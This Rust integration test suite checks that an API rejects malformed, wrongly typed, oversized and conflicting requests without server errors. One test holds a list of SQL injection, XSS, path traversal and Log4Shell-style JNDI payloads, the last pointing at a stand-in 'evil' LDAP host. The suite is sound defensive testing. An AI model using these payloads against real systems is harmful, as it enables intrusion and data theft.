//! Focused negative / adversarial input suite for representative OpenAPI operations.
//!
//! Complements the malformed-JSON and random-id sweeps in `api_coverage.rs`
//! (Part of #368). Covers wrong JSON types, oversized input, invalid IDs/enums,
//! bad pagination, injection-style strings, and easy conflict/concurrency cases.
//!
//! Requires `DATABASE_URL`. No real LLM or outbound network.

use axum::body::Body;
use axum::http::{header, Method, Request, StatusCode};
use http_body_util::BodyExt;
use serde_json::json;
use tower::ServiceExt;
use vulyk_api::auth::{AuthConfig, LoginThrottle, PasswordPolicy};
use vulyk_api::crypto::SecretsKey;
use vulyk_api::routes::{app_router, AppState};

fn test_state(pool: sqlx::PgPool) -> AppState {
    AppState {
        pool,
        secrets: SecretsKey::parse("api-negative-test-secrets-key"),
        auth: AuthConfig {
            required: true,
            jwt_secret: "api-negative-test-jwt-secret".into(),
            jwt_ttl_hours: 1,
            session_ttl_hours: 1,
        },
        login_throttle: LoginThrottle::new(),
        password_policy: PasswordPolicy::from_env(),
    }
}

async fn connect_pool() -> Option<sqlx::PgPool> {
    let Ok(database_url) = std::env::var("DATABASE_URL") else {
        eprintln!("skipping api_negative: DATABASE_URL not set");
        return None;
    };
    let pool = vulyk_api::db::connect(&database_url)
        .await
        .expect("connect api_negative database");
    vulyk_api::db::migrate(&pool)
        .await
        .expect("migrate api_negative database");
    Some(pool)
}

async fn insert_admin_token(pool: &sqlx::PgPool) -> String {
    let email = format!("api-negative+{}@example.com", uuid::Uuid::new_v4().simple());
    let password = format!("neg-{}", uuid::Uuid::new_v4());
    let user_id: uuid::Uuid = sqlx::query_scalar(
        r#"INSERT INTO users (
               email, display_name, password_hash, is_system_admin, must_change_password
           ) VALUES ($1, 'API Negative Admin', $2, TRUE, FALSE)
           RETURNING id"#,
    )
    .bind(&email)
    .bind(vulyk_api::auth::hash_password(&password).expect("hash password"))
    .fetch_one(pool)
    .await
    .expect("insert API negative admin");
    vulyk_api::auth::issue_jwt(user_id, &email, true, "api-negative-test-jwt-secret", 1)
        .expect("issue API negative JWT")
}

fn json_request(
    method: Method,
    uri: impl AsRef<str>,
    token: &str,
    body: Option<serde_json::Value>,
) -> Request<Body> {
    let mut builder = Request::builder()
        .method(method)
        .uri(uri.as_ref())
        .header(header::AUTHORIZATION, format!("Bearer {token}"));
    let body = if let Some(value) = body {
        builder = builder.header(header::CONTENT_TYPE, "application/json");
        Body::from(serde_json::to_vec(&value).expect("serialize JSON body"))
    } else {
        Body::empty()
    };
    builder.body(body).expect("negative JSON request")
}

fn raw_json_request(
    method: Method,
    uri: impl AsRef<str>,
    token: &str,
    raw: &[u8],
) -> Request<Body> {
    Request::builder()
        .method(method)
        .uri(uri.as_ref())
        .header(header::AUTHORIZATION, format!("Bearer {token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Body::from(raw.to_vec()))
        .expect("negative raw JSON request")
}

async fn read_json(response: axum::response::Response) -> serde_json::Value {
    let bytes = response
        .into_body()
        .collect()
        .await
        .expect("collect body")
        .to_bytes();
    serde_json::from_slice(&bytes).unwrap_or_else(|error| {
        panic!(
            "expected JSON body ({error}): {}",
            String::from_utf8_lossy(&bytes)
        )
    })
}

fn assert_client_error(label: &str, status: StatusCode) {
    let code = status.as_u16();
    assert!(
        (400..500).contains(&code),
        "{label}: expected 4xx, got {status}"
    );
    assert_ne!(
        status,
        StatusCode::INTERNAL_SERVER_ERROR,
        "{label}: must not 500"
    );
}

fn assert_not_server_error(label: &str, status: StatusCode) {
    assert!(status.as_u16() < 500, "{label}: must not 5xx, got {status}");
}

async fn create_project(app: &axum::Router, token: &str, suffix: &str) -> String {
    let key = format!("N{}", suffix[..6.min(suffix.len())].to_uppercase());
    let response = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            "/api/v1/projects",
            token,
            Some(json!({
                "name": format!("Negative Suite {suffix}"),
                "key": key
            })),
        ))
        .await
        .expect("create project");
    assert_eq!(
        response.status(),
        StatusCode::OK,
        "project create must succeed for negative suite fixture"
    );
    let project = read_json(response).await;
    project["id"].as_str().expect("project id").to_string()
}

/// Explicit malformed JSON shapes (complements the `{`-only sweep in `api_coverage`).
#[tokio::test]
async fn malformed_json_bodies_reject_with_4xx() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));
    let suffix = uuid::Uuid::new_v4().simple().to_string();
    let project_id = create_project(&app, &token, &suffix).await;

    let cases: Vec<(&str, &[u8])> = vec![
        ("truncated", b"{"),
        ("empty_body", b""),
        ("null_literal", b"null"),
        ("bare_array", b"[]"),
        ("trailing_junk", br#"{"name":"x","key":"MJUNK"} trailing"#),
        ("unquoted_key", br#"{name:"x","key":"MUNQ"}"#),
        ("single_quotes", br#"{'name':'x','key':'MSQ'}"#),
    ];

    for (label, raw) in cases {
        let response = app
            .clone()
            .oneshot(raw_json_request(
                Method::POST,
                "/api/v1/projects",
                &token,
                raw,
            ))
            .await
            .unwrap_or_else(|error| panic!("{label}: request failed: {error}"));
        assert_client_error(
            &format!("POST /projects malformed {label}"),
            response.status(),
        );
    }

    // Nested path with truncated body must also stay 4xx (not 500 after path parse).
    let nested = app
        .clone()
        .oneshot(raw_json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/cases"),
            &token,
            b"{\"title\":",
        ))
        .await
        .expect("malformed nested case create");
    assert_client_error("POST /cases truncated JSON", nested.status());
}

/// Wrong JSON types (string where UUID/number expected, object where array, etc.).
#[tokio::test]
async fn wrong_json_types_are_rejected() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));
    let suffix = uuid::Uuid::new_v4().simple().to_string();
    let project_id = create_project(&app, &token, &suffix).await;

    // Project name must be a string.
    let name_number = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            "/api/v1/projects",
            &token,
            Some(json!({ "name": 12345, "key": "WTTYPE" })),
        ))
        .await
        .expect("wrong-type project name");
    assert!(
        matches!(
            name_number.status(),
            StatusCode::UNPROCESSABLE_ENTITY | StatusCode::BAD_REQUEST
        ),
        "project name number → 400/422, got {}",
        name_number.status()
    );

    // Case suite_id must be UUID (or null), not an arbitrary string.
    let suite_id_string = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/cases"),
            &token,
            Some(json!({
                "title": "Wrong suite_id type",
                "suite_id": "not-a-uuid"
            })),
        ))
        .await
        .expect("wrong-type suite_id");
    assert!(
        matches!(
            suite_id_string.status(),
            StatusCode::UNPROCESSABLE_ENTITY | StatusCode::BAD_REQUEST
        ),
        "suite_id string → 400/422, got {}",
        suite_id_string.status()
    );

    // tag_ids must be an array of UUIDs, not a bare string.
    let tag_ids_string = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/cases"),
            &token,
            Some(json!({
                "title": "Wrong tag_ids type",
                "tag_ids": "oops"
            })),
        ))
        .await
        .expect("wrong-type tag_ids");
    assert!(
        matches!(
            tag_ids_string.status(),
            StatusCode::UNPROCESSABLE_ENTITY | StatusCode::BAD_REQUEST
        ),
        "tag_ids string → 400/422, got {}",
        tag_ids_string.status()
    );

    // sort_order must be a number when present.
    let sort_order_string = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/cases"),
            &token,
            Some(json!({
                "title": "Wrong sort_order type",
                "sort_order": "high"
            })),
        ))
        .await
        .expect("wrong-type sort_order");
    assert!(
        matches!(
            sort_order_string.status(),
            StatusCode::UNPROCESSABLE_ENTITY | StatusCode::BAD_REQUEST
        ),
        "sort_order string → 400/422, got {}",
        sort_order_string.status()
    );

    // Tag color as nested object instead of string.
    let color_object = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/tags"),
            &token,
            Some(json!({
                "name": "typed-color",
                "color": { "hex": "#ff0000" }
            })),
        ))
        .await
        .expect("wrong-type tag color");
    assert!(
        matches!(
            color_object.status(),
            StatusCode::UNPROCESSABLE_ENTITY | StatusCode::BAD_REQUEST
        ),
        "tag color object → 400/422, got {}",
        color_object.status()
    );
}

/// Long field values and oversized request bodies must not 500.
#[tokio::test]
async fn oversized_string_and_body_do_not_500() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));
    let suffix = uuid::Uuid::new_v4().simple().to_string();
    let project_id = create_project(&app, &token, &suffix).await;

    // ~64 KiB title — within Axum's default body limit; must not 500.
    let long_title = "T".repeat(64 * 1024);
    let long_string = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/cases"),
            &token,
            Some(json!({ "title": long_title })),
        ))
        .await
        .expect("long title case");
    assert_not_server_error("64KiB case title", long_string.status());
    assert!(
        matches!(
            long_string.status(),
            StatusCode::OK
                | StatusCode::CREATED
                | StatusCode::BAD_REQUEST
                | StatusCode::UNPROCESSABLE_ENTITY
                | StatusCode::PAYLOAD_TOO_LARGE
        ),
        "long title unexpected status {}",
        long_string.status()
    );

    // Body above Axum's default 2 MiB limit → 413 (or other 4xx), never 500.
    let oversized = format!(
        r#"{{"name":"{}","key":"OVERSZ"}}"#,
        "X".repeat(3 * 1024 * 1024)
    );
    let huge = app
        .clone()
        .oneshot(raw_json_request(
            Method::POST,
            "/api/v1/projects",
            &token,
            oversized.as_bytes(),
        ))
        .await
        .expect("oversized body");
    assert_client_error("oversized JSON body", huge.status());
}

/// Malformed path UUIDs must reject with 4xx (not route miss / 500).
#[tokio::test]
async fn invalid_uuid_path_params_are_rejected() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));

    for uri in [
        "/api/v1/projects/not-a-uuid",
        "/api/v1/projects/zzzzzzzz-zzzz-zzzz-zzzz-zzzzzzzzzzzz",
        "/api/v1/projects/00000000-0000-0000-0000-000000000001/cases/also-not-uuid",
    ] {
        let response = app
            .clone()
            .oneshot(json_request(Method::GET, uri, &token, None))
            .await
            .unwrap_or_else(|error| panic!("{uri}: request failed: {error}"));
        assert_client_error(&format!("GET {uri}"), response.status());
    }
}

/// Documented enum / policy strings reject unknown values with 400.
#[tokio::test]
async fn invalid_enums_are_rejected() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));
    let suffix = uuid::Uuid::new_v4().simple().to_string();
    let project_id = create_project(&app, &token, &suffix).await;

    let bad_policy = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            "/api/v1/projects",
            &token,
            Some(json!({
                "name": format!("Bad Policy {suffix}"),
                "key": format!("BP{}", suffix[..4].to_uppercase()),
                "ci_unmatched_policy": "delete_everything"
            })),
        ))
        .await
        .expect("invalid ci_unmatched_policy");
    assert_eq!(
        bad_policy.status(),
        StatusCode::BAD_REQUEST,
        "invalid ci_unmatched_policy must be 400"
    );

    let bad_kind = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/milestones"),
            &token,
            Some(json!({ "name": "Epic?", "kind": "epic" })),
        ))
        .await
        .expect("invalid milestone kind");
    assert_eq!(
        bad_kind.status(),
        StatusCode::BAD_REQUEST,
        "invalid milestone kind must be 400"
    );

    let bad_status = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/milestones"),
            &token,
            Some(json!({ "name": "Weird status", "status": "pending" })),
        ))
        .await
        .expect("invalid milestone status");
    assert_eq!(
        bad_status.status(),
        StatusCode::BAD_REQUEST,
        "invalid milestone status must be 400"
    );

    // Tracker integration kind is a closed set.
    let bad_integration = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/integrations"),
            &token,
            Some(json!({
                "kind": "not-a-tracker",
                "name": "Bogus",
                "base_url": "https://example.com",
                "config": {},
                "secrets": {},
                "enabled": false
            })),
        ))
        .await
        .expect("invalid integration kind");
    assert_eq!(
        bad_integration.status(),
        StatusCode::BAD_REQUEST,
        "invalid integration kind must be 400"
    );

    // Admin invite status filter is pending|accepted|all.
    let bad_invite_filter = app
        .clone()
        .oneshot(json_request(
            Method::GET,
            "/api/v1/admin/invites?status=expired",
            &token,
            None,
        ))
        .await
        .expect("invalid invite status filter");
    assert_eq!(
        bad_invite_filter.status(),
        StatusCode::BAD_REQUEST,
        "invalid invite status filter must be 400"
    );

    // Bulk case action is a closed set.
    let bad_bulk = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/cases/bulk"),
            &token,
            Some(json!({
                "action": "explode",
                "case_ids": [uuid::Uuid::new_v4().to_string()]
            })),
        ))
        .await
        .expect("invalid bulk action");
    assert_eq!(
        bad_bulk.status(),
        StatusCode::BAD_REQUEST,
        "unknown bulk action must be 400"
    );
}

/// Pagination uses `limit`/`offset` (clamped). Non-numeric query values → 4xx;
/// extreme numeric values must not 500 (API clamps).
#[tokio::test]
async fn bad_pagination_query_params() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));
    let suffix = uuid::Uuid::new_v4().simple().to_string();
    let project_id = create_project(&app, &token, &suffix).await;
    let base = format!("/api/v1/projects/{project_id}/cases");

    let non_numeric = app
        .clone()
        .oneshot(json_request(
            Method::GET,
            format!("{base}?limit=notanumber"),
            &token,
            None,
        ))
        .await
        .expect("non-numeric limit");
    assert_client_error("limit=notanumber", non_numeric.status());

    let bad_offset_type = app
        .clone()
        .oneshot(json_request(
            Method::GET,
            format!("{base}?offset=abc"),
            &token,
            None,
        ))
        .await
        .expect("non-numeric offset");
    assert_client_error("offset=abc", bad_offset_type.status());

    // Negative / huge values are clamped by PageQuery — expect success, not 500.
    for query in ["limit=-1", "limit=999999", "offset=-5", "limit=0&offset=-1"] {
        let response = app
            .clone()
            .oneshot(json_request(
                Method::GET,
                format!("{base}?{query}"),
                &token,
                None,
            ))
            .await
            .unwrap_or_else(|error| panic!("{query}: request failed: {error}"));
        assert_eq!(
            response.status(),
            StatusCode::OK,
            "clamped pagination {query} must succeed (got {})",
            response.status()
        );
        let body = read_json(response).await;
        let limit = body["limit"].as_i64().expect("limit field");
        assert!(
            (1..=500).contains(&limit),
            "{query}: limit must be clamped to 1..=500, got {limit}"
        );
        let offset = body["offset"].as_i64().expect("offset field");
        assert!(
            offset >= 0,
            "{query}: offset must be clamped to >= 0, got {offset}"
        );
    }
}

/// SQL / XSS-ish payloads in path, query, and body must not 500.
#[tokio::test]
async fn injection_style_strings_do_not_500() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));
    let suffix = uuid::Uuid::new_v4().simple().to_string();
    let project_id = create_project(&app, &token, &suffix).await;

    let payloads = [
        "' OR '1'='1",
        "1; DROP TABLE users;--",
        "<script>alert(1)</script>",
        "../../etc/passwd",
        "%00null",
        "${jndi:ldap://evil/a}",
    ];

    for payload in payloads {
        // Path: project id slot with injection string (invalid UUID → 4xx).
        let encoded = urlencoding_lite(payload);
        let path_resp = app
            .clone()
            .oneshot(json_request(
                Method::GET,
                format!("/api/v1/projects/{encoded}"),
                &token,
                None,
            ))
            .await
            .unwrap_or_else(|error| panic!("path injection request failed: {error}"));
        assert_not_server_error(&format!("path payload {payload:?}"), path_resp.status());
        assert_client_error(&format!("path payload {payload:?}"), path_resp.status());

        // Query: search / filter fields.
        let query_resp = app
            .clone()
            .oneshot(json_request(
                Method::GET,
                format!(
                    "/api/v1/projects/{project_id}/cases?q={}&priority={}",
                    encoded, encoded
                ),
                &token,
                None,
            ))
            .await
            .unwrap_or_else(|error| panic!("query injection request failed: {error}"));
        assert_not_server_error(&format!("query payload {payload:?}"), query_resp.status());

        // Body: project / tag / case text fields.
        let body_project = app
            .clone()
            .oneshot(json_request(
                Method::POST,
                "/api/v1/projects",
                &token,
                Some(json!({
                    "name": payload,
                    "description": payload,
                    "key": format!("INJ{}", uuid::Uuid::new_v4().simple().to_string()[..4].to_uppercase())
                })),
            ))
            .await
            .expect("body injection project");
        assert_not_server_error(
            &format!("project body payload {payload:?}"),
            body_project.status(),
        );

        let body_tag = app
            .clone()
            .oneshot(json_request(
                Method::POST,
                format!("/api/v1/projects/{project_id}/tags"),
                &token,
                Some(json!({ "name": payload, "color": "#112233" })),
            ))
            .await
            .expect("body injection tag");
        assert_not_server_error(&format!("tag body payload {payload:?}"), body_tag.status());

        let body_case = app
            .clone()
            .oneshot(json_request(
                Method::POST,
                format!("/api/v1/projects/{project_id}/cases"),
                &token,
                Some(json!({
                    "title": payload,
                    "description": payload,
                    "precondition": payload
                })),
            ))
            .await
            .expect("body injection case");
        assert_not_server_error(
            &format!("case body payload {payload:?}"),
            body_case.status(),
        );
    }
}

/// Easy conflict / optimistic-concurrency cases → 409.
#[tokio::test]
async fn duplicate_and_version_conflicts_return_409() {
    let Some(pool) = connect_pool().await else {
        return;
    };
    let token = insert_admin_token(&pool).await;
    let app = app_router(test_state(pool));
    let suffix = uuid::Uuid::new_v4().simple().to_string();
    let key = format!("CF{}", suffix[..6].to_uppercase());

    let first = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            "/api/v1/projects",
            &token,
            Some(json!({
                "name": format!("Conflict A {suffix}"),
                "key": key
            })),
        ))
        .await
        .expect("first project");
    assert_eq!(first.status(), StatusCode::OK);
    let project = read_json(first).await;
    let project_id = project["id"].as_str().expect("project id").to_string();

    let dup_project = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            "/api/v1/projects",
            &token,
            Some(json!({
                "name": format!("Conflict B {suffix}"),
                "key": key
            })),
        ))
        .await
        .expect("duplicate project key");
    assert_eq!(
        dup_project.status(),
        StatusCode::CONFLICT,
        "duplicate project key must be 409"
    );

    let tag_name = format!("dup-tag-{suffix}");
    let tag1 = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/tags"),
            &token,
            Some(json!({ "name": tag_name })),
        ))
        .await
        .expect("first tag");
    assert_eq!(tag1.status(), StatusCode::OK);

    let tag2 = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/tags"),
            &token,
            Some(json!({ "name": tag_name })),
        ))
        .await
        .expect("duplicate tag");
    assert_eq!(
        tag2.status(),
        StatusCode::CONFLICT,
        "duplicate tag name must be 409"
    );

    let case_resp = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/cases"),
            &token,
            Some(json!({ "title": "Concurrency case" })),
        ))
        .await
        .expect("create case");
    assert_eq!(case_resp.status(), StatusCode::OK);
    let case = read_json(case_resp).await;
    // Create returns TestCaseDetail: { case: { id, version, ... }, steps, ... }.
    let case_id = case["case"]["id"].as_str().expect("case id");
    assert_eq!(case["case"]["version"], 1);

    let stale = app
        .clone()
        .oneshot(json_request(
            Method::PUT,
            format!("/api/v1/projects/{project_id}/cases/{case_id}"),
            &token,
            Some(json!({
                "title": "Stale write",
                "expected_version": 999
            })),
        ))
        .await
        .expect("stale version put");
    assert_eq!(
        stale.status(),
        StatusCode::CONFLICT,
        "stale expected_version must be 409"
    );

    // Second unique-name conflict path (beyond tags / project keys).
    let milestone_name = format!("rel-{suffix}");
    let ms1 = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/milestones"),
            &token,
            Some(json!({ "name": milestone_name })),
        ))
        .await
        .expect("first milestone");
    assert_eq!(ms1.status(), StatusCode::OK);

    let ms2 = app
        .clone()
        .oneshot(json_request(
            Method::POST,
            format!("/api/v1/projects/{project_id}/milestones"),
            &token,
            Some(json!({ "name": milestone_name })),
        ))
        .await
        .expect("duplicate milestone");
    assert_eq!(
        ms2.status(),
        StatusCode::CONFLICT,
        "duplicate milestone name must be 409"
    );
}

/// Minimal percent-encoding for injection payloads in URLs (avoid pulling urlencoding crate).
fn urlencoding_lite(input: &str) -> String {
    let mut out = String::with_capacity(input.len() * 3);
    for byte in input.bytes() {
        match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                out.push(byte as char);
            }
            _ => out.push_str(&format!("%{byte:02X}")),
        }
    }
    out
}
